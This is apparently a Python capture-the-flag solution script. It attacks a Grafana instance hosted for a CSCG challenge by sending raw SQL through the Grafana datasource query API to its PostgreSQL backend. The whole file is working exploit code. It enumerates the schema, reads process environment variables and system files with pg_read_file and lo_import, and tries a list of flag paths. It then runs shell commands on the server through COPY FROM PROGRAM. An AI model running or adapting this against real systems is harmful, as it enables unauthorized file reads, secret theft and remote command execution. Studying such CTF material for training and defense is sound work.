import requests
import json

url = "https://vjniqqo4ff2jk4wboajcx7f7pm-3000-grafasaurus.challenge.cscg.live/api/ds/query"

headers = {
    "Content-Type": "application/json",
}

def query(sql):
    payload = {
        "queries": [
            {
                "refId": "A",
                "datasourceId": 1,
                "datasource": {
                    "type": "grafana-postgresql-datasource",
                    "uid": "P44368ADAD746BC27"
                },
                "rawSql": sql,
                "format": "table",
                "editorMode": "raw"
            }
        ],
        "from": "now-1h",
        "to": "now"
    }
    r = requests.post(url, headers=headers, json=payload)
    return r.json()

# Bước 1: liệt kê tất cả bảng
# result = query("SELECT table_name FROM information_schema.tables WHERE table_schema = 'public'")
# print(json.dumps(result, indent=2))

# Bước 2: xem tất cả cột của mọi bảng
# result = query("""
# SELECT table_name, column_name 
# FROM information_schema.columns 
# WHERE table_schema = 'public'
# ORDER BY table_name
# """)
# print(json.dumps(result, indent=2))

# # Bước 3: dump bảng dinosaurs đầy đủ
# for table in ["dinosaurs", "eras", "diets", "clades", "fossil_statistics"]:
#     print(f"\n=== {table} ===")
#     result = query(f"SELECT * FROM {table} LIMIT 100")
#     # In gọn hơn
#     frames = result["results"]["A"]["frames"][0]
#     fields = [f["name"] for f in frames["schema"]["fields"]]
#     values = frames["data"]["values"]
#     print("Columns:", fields)
#     # In vài row đầu
#     rows = list(zip(*values))
#     for row in rows[:5]:
#         print(row)

# Đọc environ và thay null byte bằng newline
# result = query("""
# SELECT convert_from(
#     replace(pg_read_binary_file('/proc/1/environ'), '\\x00'::bytea, '\\x0a'::bytea),
#     'UTF8'
# )
# """)
# print(json.dumps(result, indent=2))

# result = query("SELECT encode(pg_read_binary_file('/proc/1/environ'), 'escape')")
# print(json.dumps(result, indent=2))

# # Hoặc đọc /etc/environment
# result = query("SELECT * FROM pg_read_file('/etc/environment')")
# print(json.dumps(result, indent=2))

# # Xem các database khác trong PostgreSQL
# result = query("SELECT datname FROM pg_database")
# print(json.dumps(result, indent=2))

# # Xem tất cả schemas (có thể có schema ẩn)
# result = query("SELECT schema_name FROM information_schema.schemata")
# print(json.dumps(result, indent=2))

# # Xem user hiện tại và quyền
# result = query("SELECT current_user, session_user, pg_postmaster_start_time()")
# print(json.dumps(result, indent=2))

# files_to_try = [
#     '/flag',
#     '/flag.txt',
#     '/root/flag',
#     '/root/flag.txt',
#     '/home/postgres/flag',
#     '/var/lib/postgresql/flag',
#     '/var/lib/postgresql/flag.txt',
#     '/tmp/flag',
#     '/etc/flag',
# ]

# for f in files_to_try:
#     result = query(f"SELECT pg_read_file('{f}')")
#     status = result["results"]["A"]["status"]
#     if status == 200:
#         print(f"FOUND: {f}")
#         print(result["results"]["A"]["frames"][0]["data"]["values"])
#     else:
#         err = result["results"]["A"].get("error", "")
#         print(f"MISS: {f} → {err[:60]}")
        
# # List thư mục gốc
# result = query("SELECT pg_ls_dir('/')")
# print(json.dumps(result, indent=2))

# # List home của postgres
# result = query("SELECT pg_ls_dir('/var/lib/postgresql')")
# print(json.dumps(result, indent=2))

# result = query("SELECT pg_ls_dir('/flag')")
# print(json.dumps(result, indent=2))

# result = query("""
# CREATE TEMP TABLE flag_tmp (data text);
# COPY flag_tmp FROM '/flag';
# SELECT * FROM flag_tmp;
# """)
# print(json.dumps(result, indent=2))

# # lo_import chạy với quyền postgres superuser
# result = query("SELECT lo_import('/flag')")
# print(json.dumps(result, indent=2))

# # Thay 12345 bằng OID trả về ở trên
# result = query("SELECT encode(lo_get(12345), 'escape')")
# print(json.dumps(result, indent=2))

# Xem OS user của postgres process
result = query("""
CREATE TEMP TABLE cmd_out (data text);
COPY cmd_out FROM PROGRAM 'id';
SELECT * FROM cmd_out;
""")
print(json.dumps(result, indent=2))

# Đọc flag bằng shell
result = query("""
CREATE TEMP TABLE flag_out (data text);
COPY flag_out FROM PROGRAM 'cat /flag';
SELECT * FROM flag_out;
""")
print(json.dumps(result, indent=2))

result = query("""
CREATE TEMP TABLE flag_out (data text);
COPY flag_out FROM PROGRAM '/flag';
SELECT * FROM flag_out;
""")
print(json.dumps(result, indent=2))